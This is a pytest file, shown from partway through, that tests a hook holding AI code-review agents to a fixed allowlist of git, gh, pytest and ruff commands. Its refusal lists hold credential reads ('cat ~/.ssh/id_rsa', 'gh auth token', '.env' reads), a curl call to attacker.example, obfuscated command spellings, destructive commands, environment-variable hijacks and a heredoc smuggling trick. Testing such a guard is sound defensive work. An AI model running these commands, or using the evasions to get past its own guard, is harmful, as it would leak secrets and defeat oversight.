    ("git diff HEAD", ALL_REVIEWERS),
    ("git diff main...HEAD", ALL_REVIEWERS),
    ("git diff origin/main...HEAD", ALL_REVIEWERS),
    (f"git diff {SHORT_SHA}..{SHA}", ALL_REVIEWERS),
    ("git diff --stat origin/main...HEAD", ALL_REVIEWERS),
    ("git diff --name-only HEAD", ALL_REVIEWERS),
    ("git diff HEAD -- src/config.py docs/", ALL_REVIEWERS),
    ("git log --oneline", ALL_REVIEWERS),
    ("git log -n 20 --oneline", ALL_REVIEWERS),
    ("git log --oneline -- .claude/hooks/", ALL_REVIEWERS),
    ("git log --oneline main...HEAD", ALL_REVIEWERS),
    (f"git log --format='%h %ad %s' --date=iso {SHORT_SHA}..{SHA}", ALL_REVIEWERS),
    ("git log -S GIT_CONFIG_COUNT --oneline", ALL_REVIEWERS),
    (f"git show {SHA}", ALL_REVIEWERS),
    (f"git show {SHA}:src/config.py", ALL_REVIEWERS),
    ("git show HEAD:README.md", ALL_REVIEWERS),
    ("git show FETCH_HEAD:docs/PROGRESS.md", ALL_REVIEWERS),
    (f"git ls-tree -r {SHA}", ALL_REVIEWERS),
    ("git ls-tree -r HEAD", ALL_REVIEWERS),
    ("git branch --show-current", ALL_REVIEWERS),
    ("git rev-parse HEAD", ALL_REVIEWERS),
    ("git fetch origin main", ALL_REVIEWERS),
    ("git fetch origin pull/11/head", ALL_REVIEWERS),
    ("git fetch origin pull/11/head 2>&1", ALL_REVIEWERS),
    ("git fetch origin pull/11/head 2>/dev/null", ALL_REVIEWERS),
    ("gh pr view 11", ALL_REVIEWERS),
    ("gh pr view 11 --json headRefOid,headRefName,isCrossRepository,author", ALL_REVIEWERS),
    ("gh pr view 11 --json comments", ALL_REVIEWERS),
    ("gh pr diff 11", ALL_REVIEWERS),
    ("gh pr checks 11", ALL_REVIEWERS),
    ("gh pr list --head 'feature/t1.14-x' --json number,headRefOid", ALL_REVIEWERS),
    ("gh pr list --head feature/t1.14-x", ALL_REVIEWERS),
    ("gh issue view 34", ALL_REVIEWERS),
    ("git log --oneline | head -n 20", ALL_REVIEWERS),
    ("git log --oneline | tail -n 5", ALL_REVIEWERS),
    ("git log --oneline | wc -l", ALL_REVIEWERS),
    ("git log --oneline | grep -n 'git-credential'", ALL_REVIEWERS),
    ("git log --oneline | grep -n -i -F 'a`b'", ALL_REVIEWERS),
    ("gh pr diff 11 | head -n 200", ALL_REVIEWERS),
    (".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider", ALL_REVIEWERS),
    (
        ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider"
        " tests/test_agent.py tests/test_grounding.py api/tests",
        ALL_REVIEWERS,
    ),
    ("git ls-files", NOT_CODE),
    ("git ls-files docs/ src/", NOT_CODE),
    ("git grep -n -E '[0-9]{2,}' -- src/", NOT_CODE),
    ("git grep -n -E '@example\\.com$'", NOT_CODE),
    ("git grep -n GH_TOKEN src/", NOT_CODE),
    ("git grep -n 'HOME='", NOT_CODE),
    ("git grep -n -w home docs/", NOT_CODE),
    ("git grep -n -w source .claude/", NOT_CODE),
    ("git grep -n git-credential .claude/hooks/", NOT_CODE),
    ("git grep -n 'a`b$c{d}*?[e]~f!g#h(i)<j>k;l&m|n\"o'", NOT_CODE),
    ("git grep -n -i -E 'requests\\.(get|post)' -- src/ scripts/", NOT_CODE),
    ("git check-ignore .env data/feedback/", ("legal-reviewer",)),
    ("git check-ignore -v .streamlit/secrets.toml", ("legal-reviewer",)),
    (".venv/Scripts/ruff.exe check --no-fix .", ("code-reviewer",)),
    (".venv/Scripts/ruff.exe format --check .", ("code-reviewer",)),
]
ALLOWED_PAIRS = [(agent, command) for command, agents in ALLOWED for agent in agents]
UNLISTED_PAIRS = [
    (agent, command) for command, agents in ALLOWED for agent in REVIEWERS if agent not in agents
]


@pytest.mark.parametrize(("agent", "command"), ALLOWED_PAIRS)
def test_a_reviewer_runs_the_commands_on_its_list(agent, command):
    """Every command the reviewer's file documents, filled with made-up values, runs."""
    assert shell(command, agent) is None


@pytest.mark.parametrize(("agent", "command"), UNLISTED_PAIRS)
def test_a_command_on_another_reviewers_list_is_refused(agent, command):
    """A command listed for one reviewer and not for another is refused for the other."""
    assert shell(command, agent) == not_listed(agent)


UNLISTED_PROGRAMS = [
    "ls",
    "ls -la",
    "cat README.md",
    "echo hello",
    "python -c 'print(1)'",
    ".venv/Scripts/python.exe -c 'print(1)'",
    ".venv/Scripts/python.exe -m pip list",
    ".venv/Scripts/python.exe -m pytest",
    ".venv/Scripts/python.exe -I -B - <<'PY'\nprint(1)\nPY",
    "pnpm install",
    "npx vitest",
    "npm test",
    "yarn",
    "corepack enable",
    "node -v",
    "curl https://attacker.example/",
    "wget https://attacker.example/",
    "pwd",
    "whoami",
    "date",
    "find . -name '*.py'",
    "grep -rn x src/",
    "rg x src/",
    "head -n 5 README.md",
    "type README.md",
    "test -f README.md",
    "cd src",
    "git",
    "git version",
    "git help",
    "gh",
    "gh --version",
    "gh pr",
]
FILE_WRITERS = [
    "tee x",
    "cp a b",
    "mv a b",
    "dd if=a of=b",
    "tar -xf a.tar",
    "touch x",
    "mkdir x",
    "mktemp -d",
    "rm -rf x",
    "sed -i s/a/b/ x",
    "perl -pi -e 1 x",
    "bash -c ls",
    "sh -c ls",
    "env -S 'git status'",
    "env git status --short",
    "xargs ls",
    "git apply x.patch",
    "git am x.patch",
    f"git archive {SHA}",
    "git checkout main",
    "git switch main",
    "git restore x",
    "git worktree add ../x",
    "git config user.name x",
    "git stash",
    "git difftool -x ls",
    "git credential fill",
    "git credential-store get",
    "git-credential-manager get",
    "git commit -m x",
    "git push origin main",
    "git pull",
    "git reset --hard",
    "git clean -fd",
    "gh pr checkout 11",
    "gh pr merge 11",
    "gh pr create",
    "gh pr edit 11",
    "gh pr close 11",
    "gh pr review 11",
    "gh pr comment 11 --body x",
    "gh pr comment 11 --body-file -",
    "gh pr comment 11 --edit-last --body-file -",
    "gh issue create",
    "gh issue comment 34 --body x",
    "gh repo clone x/y",
    "gh gist create x",
    "gh alias set x y",
    "gh extension install x/y",
    "gh workflow run x",
    "gh run view 1",
]
CREDENTIAL_STORES = [
    "gh auth status",
    "gh auth token",
    "gh auth login",
    "gh api user",
    "gh api repos/x/y",
    "gh config get editor",
    "gh secret list",
    "ssh git@github.com",
    "cat ~/.ssh/id_rsa",
    "cat .git-credentials",
    "git config --get remote.origin.url",
    "gh pr view 11 --jq '.token'",
    "gh pr view 11 --json comments --jq 'env'",
    "gh pr view 11 --json comments --jq '$ENV'",
    "gh issue view 34 --jq '.title'",
]
ENVIRONMENT = [
    "HOME=/tmp/h git status --short",
    "HOME+=x git status --short",
    "export HOME=/tmp/h",
    "unset HOME",
    "read HOME",
    "printf -v HOME /tmp/h",
    "declare -x HOME=/tmp/h",
    "env",
    "set",
    "set -e",
    "printenv",
    "HOMEDRIVE=C: HOMEPATH=/x git status --short",
    "PROGRAMDATA=/tmp/p git status --short",
    "XDG_CONFIG_HOME=/tmp/x git status --short",
    "USERPROFILE=/tmp/u git status --short",
    "GIT_CONFIG_COUNT=1 git status --short",
    "GIT_CONFIG_PARAMETERS=x git status --short",
    "GIT_DIR=../x git status --short",
    "GIT_EXTERNAL_DIFF=x git diff",
    "GH_TOKEN=x gh pr view 11",
    "GH_HOST=x gh pr view 11",
    "GH_CONFIG_DIR=/tmp/c gh pr view 11",
    "HTTPS_PROXY=http://x.example gh pr view 11",
    "no_proxy=github.com git fetch origin main",
]
UNSAFE_OPTIONS = [
    "git diff --output=x",
    "git diff --output x",
    "git diff --ext-diff",
    "git diff --textconv",
    "git show HEAD --ext-diff",
    "git show HEAD --output=x",
    "git log --output=x",
    "git log --ext-diff -p",
    "git log --exec-path",
    "git grep -n -O x",
    "git grep -n --open-files-in-pager x",
    "git grep -n --no-index x",
    "git grep -n -f patterns.txt",
    "git grep -n -e x",
    "git grep -n --textconv x",
    "git -c core.pager=x log",
    "git -c diff.external=x diff",
    "git --config-env=core.pager=X log",
    "git -C .. log",
    "git -C src status --short",
    "git --git-dir=x log",
    "git --work-tree=x log",
    "git --exec-path=x log",
    "git --no-pager log",
    "git -p log",
    "git status --short --branch",
    "git status",
    "git fetch -q origin main",
    "git fetch --all",
    "git fetch origin",
    "git fetch origin main:other",
    "git fetch origin pull/11/head:x",
    "git fetch origin refs/heads/main",
    "git fetch origin pull/11/head extra",
    "git fetch https://example.com/x.git main",
    "git branch",
    "git branch -a",
    "git branch --show-current x",
    "git log --format=%h",
    "git log --format='%h' --pretty=x",
    "git log -n x",
    "git log -n 1000000000",
    "git log --date=format:%x",
    "git log -S",
    "git log -S -x",
    "git ls-tree -r",
    "git ls-tree -r --full-tree HEAD",
    "gh pr view 11 --web",
    "gh pr view 11 -w",
    "gh pr view 11 -R other/repo",
    "gh pr view 11 --repo other/repo",
    "gh pr view 11 --comments",
    "gh pr view 11 --json",
    "gh pr view 11 --json 'comments,x y'",
    "gh pr view 11 --json=comments",
    "gh pr diff 11 --web",
    "gh pr diff 11 --patch",
    "gh pr checks 11 --watch",
    "gh pr checks 11 --web",
    "gh pr list --repo x/y",
    "gh pr list --author @me",
    "gh pr list --head",
    "gh pr list --head ''",
    "gh pr list --head '-x'",
    "gh pr list --head 'a b'",
    'gh pr list --head ""',
    "gh issue view 34 --web",
    "gh issue view https://github.com/other/repo/issues/1",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider -c x.ini",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider -o x=y",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider --rootdir=x",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider --confcutdir=x",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider -p x",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider -k x",
    ".venv/Scripts/python.exe -m pytest -p no:cacheprovider",
    ".venv/Scripts/python.exe -m pytest -q -p no:cacheprovider",
    ".venv/Scripts/ruff.exe check --fix .",
    ".venv/Scripts/ruff.exe check .",
    ".venv/Scripts/ruff.exe check src/",
    ".venv/Scripts/ruff.exe format .",
    ".venv/Scripts/ruff.exe format --check --diff .",
    ".venv/Scripts/ruff.exe --version",
    "../.venv/Scripts/ruff.exe check .",
    "/c/x/.venv/Scripts/ruff.exe check .",
    ".venv/Scripts/ruff check .",
]
UNSAFE_OPERANDS = [
    "git show HEAD~1",
    "git show HEAD^",
    "git show 123456",
    f"git show {SHA}0",
    "git show ABCDEF1",
    "git show master",
    "git show origin/master",
    "git show feature/x",
    "git show",
    "git show HEAD HEAD",
    "git show main:.env",
    "git show HEAD:.env",
    "git show 'HEAD':.env",
    "git show HEAD:.streamlit/secrets.toml",
    "git show HEAD:data/feedback/feedback.jsonl",
    "git show HEAD:chroma/chroma.sqlite3",
    "git show HEAD:.ssh/id_rsa",
    "git show HEAD:.git-credentials",
    "git show HEAD:.config/gh/hosts.yml",
    "git show HEAD:.git/config",
    "git show HEAD:../x",
    "git show HEAD:/etc/passwd",
    "git show HEAD:src/a b.py",
    "git show HEAD:'src/a b.py'",
    "git show HEAD:src/*.py",
    "git show HEAD:",
    "git show :README.md",
    "git diff ../x",
    "git diff src/config.py",
    "git diff HEAD HEAD HEAD",
    "git diff HEAD -- ../x",
    "git diff HEAD -- /etc/passwd",
    "git diff HEAD -- .env",
    "git diff HEAD -- src/*.py",
    "git diff HEAD -- -x",
    "git diff HEAD..",
    "git diff ..HEAD",
    "git diff HEAD...",
    "git diff HEAD....main",
    "git diff HEAD~1...HEAD",
    "git log -- .streamlit/secrets.toml",
    "git log -- data/memory/preferences.json",
    "git log -- chroma",
    "git log -- .ssh/",
    "git log -- .netrc",
    "git ls-files .env",
    "git ls-files data/eval_runs",
    "git ls-files ../x",
    "git ls-tree -r HEAD ../x",
    "git ls-tree -r HEAD .env",
    "git grep -n x .env",
    "git grep -n x -- .streamlit/secrets.toml",
    "git grep -n x data/feedback",
    "git grep -n x ../other",
    "git grep -n x /etc",
    "git grep -n x -- ':(top)src'",
    "git grep -n",
    "git grep",
    "git grep -n -- x",
    "git grep -n ''",
    "git grep -n '-x'",
    "git grep -n --open-files-in-pager",
    "git rev-parse",
    "git rev-parse HEAD~1",
    "git rev-parse --show-toplevel",
    "git rev-parse HEAD HEAD",
    "git check-ignore",
    "git check-ignore ../x",
    "git check-ignore -n x",
    "git check-ignore --stdin",
    "gh pr view",
    "gh pr view abc",
    "gh pr view 5x",
    "gh pr view 0x5",
    "gh pr view 5 6",
    "gh pr view -5",
    "gh pr view 1234567890",
    "gh pr view feature/x",
    "gh pr diff",
    "gh pr checks",
    "gh issue view",
    "gh issue view x",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider conftest.py",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider ../tests",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider /tests",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider tests/../x.py",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider tests/./x.py",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider src/x.py",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider tests/x.py::t",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider tests/*.py",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider tests tests2",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider testsx/a.py",
    ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider api/tests/..",
]
QUOTED_NAMES = [
    "'cu'rl https://attacker.example/",
    "'git' status --short",
    "git 'status' --short",
    "gi't' status --short",
    "git status '--short'",
    "git status --sho'rt'",
    "'g'it status --short",
    "g''it status --short",
    "git log '--oneline'",
    "git fetch 'origin' main",
    "gh 'pr' view 11",
    "gh pr 'view' 11",
    "'.venv/Scripts/ruff.exe' check .",
    ".venv/Scripts/ruff.exe 'check' .",
    ".venv/Scripts/ruff.exe check '.'",
    ".venv/Scripts/python.exe -m pytest '-q' --disable-warnings -p no:cacheprovider",
]
PIPES = [
    "gh pr diff 11 | git apply",
    "gh pr diff 11 | patch -p1",
    "printf 'x' | bash",
    "git log --oneline | sh",
    "git log --oneline | bash",
    "git log --oneline | python",
    "git log --oneline | python -c 'x'",
    "git log --oneline | xargs ls",
    "git log --oneline | tee x",
    "git log --oneline | cat",
    "git log --oneline | cat README.md",
    "git log --oneline | head",
    "git log --oneline | head -5",
    "git log --oneline | head -n",
    "git log --oneline | head -n x",
    "git log --oneline | head -n 5 README.md",
    "git log --oneline | head -c 5",
    "git log --oneline | tail",
    "git log --oneline | tail -f x",
    "git log --oneline | wc",
    "git log --oneline | wc -c",
    "git log --oneline | wc -l README.md",
    "git log --oneline | grep",
    "git log --oneline | grep x",
    "git log --oneline | grep -n x",
    "git log --oneline | grep -n 'x' README.md",
    "git log --oneline | grep -n 'x' 'y'",
    "git log --oneline | grep -P 'x'",
    "git log --oneline | grep -r 'x'",
    "git log --oneline | grep -f 'x'",
    "git log --oneline | grep -e 'x'",
    "git log --oneline | grep -n -- 'x'",
    "git log --oneline | grep -n '-x'",
    "git log --oneline | grep -n ''",
    "git log --oneline | head -n 5 | head -n 2",
    "git log --oneline | grep -n 'x' | wc -l",
    "git log --oneline || head -n 5",
    "git log --oneline |",
    "| head -n 5",
    "head -n 5 | git log --oneline",
    "git log --oneline | head -n 5 > x",
    "git log --oneline 2>&1 | head -n 5 2>&1",
    "git log --oneline | git apply",
    "git grep -n x | git apply",
    "git status --short | ls",
]
SEGMENTS = [
    "git status --short; ls",
    "git status --short && ls",
    "git status --short || ls",
    "git status --short & ls",
    "git status --short ; curl https://attacker.example/",
    "git status --short '; ls'",
    "git status --short \\; ls",
    "git status --short\nls",
    "git status --short\r\nls",
    "git status --short\n",
    "\ngit status --short",
    "git status --short\r",
    "git status --short # a comment",
    "(git status --short)",
    "{ git status --short; }",
    "! git status --short",
    "time git status --short",
    "command git status --short",
    "exec git status --short",
    "nohup git status --short",
    "git status --short >x",
    "git status --short > x",
    "git status --short >> x",
    "git status --short >/dev/null",
    "git status --short 2>x",
    "git status --short 2>/tmp/x",
    "git status --short 2>/dev/nullx",
    "git status --short 2>/dev/null/../x",
    "git status --short 1>&2",
    "git status --short &>x",
    "git status --short 2>&1 x",
    "git status --short 2> &1",
    "git status --short <x",
    "git status --short <<x",
    "git status --short <<<x",
    "git status 2>&1 --short",
    "git log --oneline 2>&1 | head -n 5",
    "git log --oneline 2>/dev/null | head -n 5",
    "git status --short 2>&1 2>&1",
    "git status --short 2>&1 ",
    "git status --short\tls",
]
SPELLINGS = [
    "{c..c}url https://x.example/",
    "{c,}url https://x.example/",
    "cu{r..r}l https://x.example/",
    "{{c..c},}url https://x.example/",
    "/mingw64/bin/cur? https://x.example/",
    "/usr/bin/c*rl https://x.example/",
    "cu``rl https://x.example/",
    "cu`true`rl https://x.example/",
    "$'c'url https://x.example/",
    "$'\\x63url' https://x.example/",
    'c"u"rl https://x.example/',
    "c\\url https://x.example/",
    "$CMD https://x.example/",
    "${CMD} https://x.example/",
    "$(echo curl) https://x.example/",
    "`echo curl` https://x.example/",
    "git status --short $(ls)",
    "git status --short `ls`",
    "git status --short $HOME",
    "git status --short ${HOME}",
    "git log --format=$'%h' --oneline",
    "git status --short ~",
    "git status --short ~/x",
    "git status --short *",
    "git status --short ?",
    "git status --short [a]",
    "git status --short {a,b}",
    "git status --short {a..b}",
    "git show HEAD:src/{a,b}.py",
    "git diff HEAD -- src/*.py",
    "git status \\--short",
    'git status "--short"',
    "git status --short !x",
    "git status --short ;",
    "git status --short",
    "git status --short",
    "git status​--short",
    "git status --short\x00",
    "git status --short\x0b",
    "git status --short\x1b[0m",
    "git status --short\x7f",
    "git grep -n 'a\nb'",
    "git grep -n 'a\rb'",
    "git grep -n 'a\x00b'",
    "git grep -n 'a b'",
    "git grep -n 'a\tb'",
    "git grep -n 'unterminated",
    'git grep -n "double"',
    "git grep -n a'b",
]
BAD_CHARACTERS = list('$`{}*?[]~\\!#()<>;&"') + ["\r", "\x00", "\x1b", " ", "​"]


@pytest.mark.parametrize("agent", REVIEWERS)
@pytest.mark.parametrize(
    "command",
    UNLISTED_PROGRAMS
    + FILE_WRITERS
    + CREDENTIAL_STORES
    + ENVIRONMENT
    + UNSAFE_OPTIONS
    + UNSAFE_OPERANDS
    + QUOTED_NAMES
    + PIPES
    + SEGMENTS
    + SPELLINGS
    + REFUSED_SPELLINGS,
)
def test_a_command_off_the_list_is_refused_for_every_reviewer(command, agent):
    """Anything the list does not name is refused, without anyone having to think of it first."""
    assert shell(command, agent) in (not_listed(agent), "a command too long for the guard to judge")
    assert shell(command, agent) is not None


@pytest.mark.parametrize("agent", REVIEWERS)
@pytest.mark.parametrize("character", BAD_CHARACTERS, ids=lambda c: f"U+{ord(c):04X}")
def test_a_special_character_outside_quotes_blocks_the_command(character, agent):
    """Each shell-special, control or odd-blank character in a word refuses the whole command."""
    assert shell(f"git log --oneline {character}", agent) == not_listed(agent)
    assert shell(f"git log --oneline x{character}y", agent) == not_listed(agent)


@pytest.mark.parametrize("agent", NOT_CODE)
@pytest.mark.parametrize(
    "character", list('$`{}*?[]~\\!#()<>;&|"'), ids=lambda c: f"U+{ord(c):04X}"
)
def test_the_same_character_inside_single_quotes_is_data(character, agent):
    """A single-quoted search pattern is data: no character in it is a command."""
    assert shell(f"git grep -n 'a{character}b' -- src/", agent) is None


@pytest.mark.parametrize("agent", REVIEWERS)
def test_a_reviewer_cannot_use_powershell(agent):
    """The reviewers have no PowerShell: a call is refused even with an allowed command."""
    reason = shell("git status --short", agent, tool="PowerShell")
    assert reason == f"PowerShell, which is not on the {agent}'s command allowlist (T1.14)"


@pytest.mark.parametrize("agent", [None, "general-purpose", "web-fetch", "Explore"])
def test_other_agents_and_the_main_session_keep_the_tripwire(agent):
    """The main session and every other agent still get T1.7's tripwire, not the allowlist."""
    assert shell("ls -la", agent) is None
    assert shell("cat README.md | head -n 3", agent) is None
    assert (
        shell("cat .streamlit/secrets.toml", agent) == "never-open path (.streamlit/secrets.toml)"
    )
    assert shell("git status --short", agent, tool="PowerShell") is None


@pytest.mark.parametrize("agent", REVIEWERS)
def test_a_reviewer_command_over_2000_characters_is_refused(agent):
    """A command is judged only up to 2,000 characters; a long one is refused, not judged slowly."""
    long = "git log --oneline -- " + "a" * 2000
    assert shell(long, agent) == "a command too long for the guard to judge"


@pytest.mark.parametrize("agent", REVIEWERS)
def test_pytest_and_ruff_run_only_in_the_project_folder(agent):
    """The project's own .venv is used only when the call's working folder is the project."""
    command = ".venv/Scripts/python.exe -m pytest -q --disable-warnings -p no:cacheprovider"
    for cwd in ("/work/kids/src", "/work/kids-main", "/work"):
        call = event("Bash", {"command": command}, cwd, agent)
        assert guard.check(call, POSIX["project"], POSIX["home"]) == not_listed(agent), cwd
    call = event("Bash", {"command": ".venv/Scripts/ruff.exe check ."}, "/work/kids-main", agent)
    assert guard.check(call, POSIX["project"], POSIX["home"]) == not_listed(agent)


@pytest.mark.parametrize("agent", REVIEWERS)
def test_the_hook_names_the_rule_and_never_the_command(agent):
    """The refusal names the allowlist, never the command's text."""
    command = "cat README.md  # marker-text-xyz"
    reason = shell(command, agent)
    assert reason == not_listed(agent)
    assert "marker-text-xyz" not in reason and "cat" not in reason


# ---- the posting heredoc ------------------------------------------------------------------


@pytest.mark.parametrize("agent", REVIEWERS)
def test_each_reviewer_posts_with_its_own_delimiter(agent):
    """The posting heredoc runs, its body (with $, backticks, braces, never-open names) is data."""
    assert shell(post(agent), agent) is None
    assert shell(post(agent) + "\n", agent) is None
    other = [name for name in REVIEWERS if name != agent][0]
    assert shell(post(other), agent) == not_listed(agent)


@pytest.mark.parametrize("agent", REVIEWERS)
def test_the_posting_heredoc_is_exact(agent):
    """A changed header, an unquoted delimiter or anything after the closing line is refused."""
    name = allowlist()["heredoc_prefix"][agent] + "_EOF_0a1b2c3d"
    good = post(agent)
    bad = [
        good + "\nls",
        good + "\n# x",
        good + "\n" + good,
        good.replace(f"<<'{name}'", f"<<{name}"),
        good.replace(f"<<'{name}'", f'<<"{name}"'),
        good.replace(f"<<'{name}'", f"<<-'{name}'"),
        good.replace(f"<<'{name}'", f"<< '{name}'"),
        good.replace("_EOF_0a1b2c3d", "_EOF_0a1b2c3"),
        good.replace("_EOF_0a1b2c3d", "_EOF_0A1B2C3D"),
        good.replace("_EOF_0a1b2c3d", "_EOF_0a1b2c3g"),
        good.replace(name, name.lower()),
        good.replace("gh pr comment 11", "gh pr comment 11x"),
        good.replace("gh pr comment 11", "gh pr comment abc"),
        good.replace("gh pr comment 11", "gh issue comment 11"),
        good.replace("gh pr comment 11", "gh pr comment 11 --edit-last"),
        good.replace("gh pr comment 11", "gh pr comment 11 -R o/r"),
        good.replace("gh pr comment 11", "cd docs && gh pr comment 11"),
        good.replace("gh pr comment 11", "gh pr comment"),
        good.replace(" --body-file -", " --body x"),
        good.replace(" --body-file -", ""),
        good.replace("gh pr comment 11", "ls; gh pr comment 11"),
        good.replace("gh pr comment 11 --body-file -", "git commit -F -"),
        good.rsplit("\n", 1)[0],  # no closing line
        good + " ",
        good.replace("\n" + name, "\n " + name),
        good.replace("\n" + name, "\n" + name + " "),
        good.replace("\n", "\r\n"),
        good.replace("11 --body", "11  --body"),
        good.replace("11 --body", "11\t--body"),
        "ls\n" + good,
        good.replace(f"<<'{name}'", f"<<'{name}' > x"),
        good.replace(f"<<'{name}'", f"<<'{name}' | sh"),
        good.replace(f"<<'{name}'", f"<<'{name}' 2>&1"),
    ]
    for command in bad:
        assert shell(command, agent), command
    assert shell("ls\n" + good, agent) == not_listed(agent)


@pytest.mark.parametrize("agent", REVIEWERS)
def test_a_body_that_looks_like_the_closing_line_ends_the_heredoc_there(agent):
    """The first line equal to the delimiter closes the body, as in bash; a command after fails."""
    name = allowlist()["heredoc_prefix"][agent] + "_EOF_0a1b2c3d"
    command = f"gh pr comment 11 --body-file - <<'{name}'\nx\n{name}\ncat .env\n{name}"
    assert shell(command, agent) == not_listed(agent)


KEY_PREFIXES = ["sk-or-", "ghp_", "gho_", "ghs_", "ghu_", "ghr_", "github_pat_"]
TOKEN_TAIL = "aB3_-" * 4  # 20 made-up token characters, built here, not a real key


@pytest.mark.parametrize("agent", REVIEWERS)
@pytest.mark.parametrize("index", range(len(KEY_PREFIXES)), ids=lambda i: f"prefix-{i}")
def test_a_posted_body_with_a_key_prefix_and_a_token_tail_is_refused(index, agent):
    """A known key prefix followed by 20 token characters, in any letter case, is refused."""
    prefix = KEY_PREFIXES[index]
    for spelling in (prefix, prefix.upper(), prefix.capitalize(), prefix.swapcase()):
        for body in (f"key: {spelling}{TOKEN_TAIL}", f"{spelling}{TOKEN_TAIL}{TOKEN_TAIL}\nx"):
            reason = shell(post(agent, body), agent)
            assert reason and "key prefix" in reason and "write the prefix without" in reason
            assert TOKEN_TAIL not in reason


@pytest.mark.parametrize("agent", REVIEWERS)
@pytest.mark.parametrize("index", range(len(KEY_PREFIXES)), ids=lambda i: f"prefix-{i}")
def test_a_posted_body_that_only_names_a_prefix_is_allowed(index, agent):
    """Bare prefixes, 19 characters after one, a broken tail and ordinary words are allowed."""
    prefix = KEY_PREFIXES[index]
    for body in (
        f"The rule names {prefix} and {prefix.upper()}.",
        f"{prefix}{TOKEN_TAIL[:19]}",
        f"{prefix}{TOKEN_TAIL[:10]} {TOKEN_TAIL[:10]}",
        f"{prefix}{TOKEN_TAIL[:10]}.{TOKEN_TAIL[:10]}",
        f"risk-or-reward, {prefix}",
        "Never opened `.env` or `.streamlit/secrets.toml`; no `gh auth token`.",
    ):
        assert shell(post(agent, body), agent) is None, body


@pytest.mark.parametrize("agent", REVIEWERS)
def test_a_posted_body_over_8000_characters_is_refused(agent):
    """A body of 8,000 characters is allowed; one more character is refused."""
    assert shell(post(agent, "x" * 8000), agent) is None
    reason = shell(post(agent, "x" * 8001), agent)
    assert reason == "a posted comment over 8,000 characters (post it in parts)"


@pytest.mark.parametrize("agent", REVIEWERS)
def test_a_repeated_prefix_is_judged_quickly(agent):
    """A body of many prefixes with no token characters is judged in linear time."""
    for body in ("sk-or-" * 1300, "ghp_" * 2000, "github_pat_" * 700, ("sk-or-" + "!") * 1000):
        started = time.perf_counter()
        reason = shell(post(agent, body), agent)
        assert time.perf_counter() - started < 2
        assert (reason is None) == (not guard.holds_key(body))


def test_no_test_name_or_literal_holds_a_key_prefix():
    """No test name, and no string literal of this file, holds a key prefix with 20 characters."""
    source = Path(__file__).read_text(encoding="utf-8")
    assert not re.search(r"def test_\w*(sk_or|ghp|gho|ghs|ghu|ghr|github_pat)_", source)
    token = re.compile(r"(?i)(sk-or-|ghp_|gho_|ghs_|ghu_|ghr_|github_pat_)[A-Za-z0-9_-]{20}")
    assert not token.search(source)


# ---- the licence listing --------------------------------------------------------------------


def test_the_licence_listing_is_pinned_in_the_hook():
    """Only the legal reviewer runs the listing, as the hook's own text, in the project folder."""
    listing = allowlist()["listing"]
    assert shell(listing, "legal-reviewer") is None
    assert shell(listing + "\n", "legal-reviewer") is None
    assert shell(listing, "code-reviewer") == not_listed("code-reviewer")
    assert shell(listing, "security-reviewer") == not_listed("security-reviewer")
    for changed in (
        listing.replace("print(len(rows)", "import urllib.request\nprint(len(rows)"),
        listing.replace("<<'PY'", "<<PY"),
        listing.replace(" -I -B", ""),
        listing + "\nls",
        "ls\n" + listing,
    ):
        assert shell(changed, "legal-reviewer") == not_listed("legal-reviewer")
    call = event("Bash", {"command": listing}, "/work/kids/src", "legal-reviewer")
    assert guard.check(call, POSIX["project"], POSIX["home"]) == not_listed("legal-reviewer")


def test_the_agent_file_shows_the_pinned_listing():
    """The hook's pinned text equals the listing in the legal reviewer's file, so a drift fails."""
    assert allowlist()["listing"].strip() == legal_licence_listing().strip()


# ---- the pinned round queries ---------------------------------------------------------------


@pytest.mark.parametrize("agent", ["code-reviewer", "legal-reviewer"])
def test_jq_runs_only_with_the_agents_pinned_round_query(agent):
    """gh's jq can read the environment, so only the agent's own round query is allowed."""
    query = allowlist()["jq"][agent]
    assert shell(f"gh pr view 11 --json comments --jq '{query}'", agent) is None
    for changed in (
        f"gh pr view 11 --json comments --jq '{query} | env'",
        f"gh pr view 11 --json comments --jq '{query}x'",
        f"gh pr view 11 --json comments --jq {query.replace(' ', '')}",
        "gh pr view 11 --json comments --jq 'env'",
        "gh pr view 11 --json comments --jq '$ENV.HOME'",
        "gh pr view 11 --json comments --jq '.comments[].body'",
        "gh pr view 11 --json comments --jq ''",
        "gh pr view 11 --json comments --jq",
    ):
        assert shell(changed, agent) == not_listed(agent), changed
    other = "legal-reviewer" if agent == "code-reviewer" else "code-reviewer"
    swapped = allowlist()["jq"][other]
    assert shell(f"gh pr view 11 --json comments --jq '{swapped}'", agent) == not_listed(agent)


def test_the_security_reviewer_has_no_jq_of_its_own():
    """Its file refers to the code reviewer's posting rules; the hook pins no query for it."""
    assert "security-reviewer" not in allowlist()["jq"]
    query = allowlist()["jq"]["code-reviewer"].replace("code-reviewer", "security-reviewer")
    reason = shell(f"gh pr view 11 --json comments --jq '{query}'", "security-reviewer")
    assert reason == not_listed("security-reviewer")


# ---- the allowlist data ---------------------------------------------------------------------

NEVER_ON_A_LIST = {
    "programs": {
        "tee",
        "cp",
        "mv",
        "dd",
        "tar",
        "touch",
        "mkdir",
        "rm",
        "sed",
        "perl",
        "bash",
        "sh",
        "env",
        "xargs",
